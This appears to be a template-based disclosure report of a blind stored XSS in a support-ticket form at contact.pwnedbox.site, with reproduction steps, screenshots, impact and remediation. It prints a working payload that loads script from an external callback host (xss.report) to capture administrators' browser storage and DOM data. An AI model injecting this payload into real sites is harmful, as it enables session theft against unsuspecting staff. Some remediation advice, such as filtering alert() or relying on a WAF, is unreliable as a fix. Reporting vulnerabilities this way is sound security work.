## Title
Blind XSS - ZAP-Hosting
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://contact.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
The support ticket form accepts user-controlled input in the Name, Subject, and Message fields. A JavaScript payload containing an external script from xss.report was submitted through the ticket form. The submitted content was stored and later triggered a callback when the ticket was viewed through the administrative interface, demonstrating Blind Stored Cross-Site Scripting (Blind XSS).

The callback dashboard recorded activity associated with the vulnerable page and displayed browser-side information, including session storage, local storage, and DOM data.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1.Open the affected URL: https://contact.pwnedbox.site/
2.Open the Create ticket via mail form.
3.Enter the following payload into the Name, Subject, and Message fields: "><script src=https://xss.report/c/akarshit ></script>4.
4.Complete the required email field and CAPTCHA, then submit the ticket.
5.Access the administrative interface and open the submitted ticket.
6.Check the xss.report callback dashboard for activity associated with the submitted payload.
7.Review the callback details to observe the captured browser-side information.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
Image 1: Support ticket form with the payload entered into Name, Subject, and Message.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/f09bc2b9-b0b7-4048-a4af-e5e1d40ccc80" />

image 2: Administrative login page
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/7cd7216a-93b6-4f02-a421-cd15384eb411" />

Image 3: Submitted ticket displayed in the administrative interface.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/8dd77662-5902-478d-9c1e-67fe9aa602b9" />

Image 4: xss.report activity dashboard showing callbacks from the affected page.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/5df419f5-67a7-429b-bc4f-8841999fbcfd" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
1.It allows attackers to hijack user session

2.It potentially leads to full account takeover

3.It allows to perform unauthorized actions within the vulnerable application

## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1.Filter out HTML tags like: <script>, <img>, <svg> from the Report Name field before saving anything to the database

2.Filter out JavaScript methods like: alert(), confirm(), prompt() so even if a tag slips through the method won't execute

3.If you're using PHP then use htmlspecialchars() function before rendering any user input back to the page

4.Use Cloudflare as they have so many WAF rules that almost all XSS payloads will be blocked automatically before even reaching the server
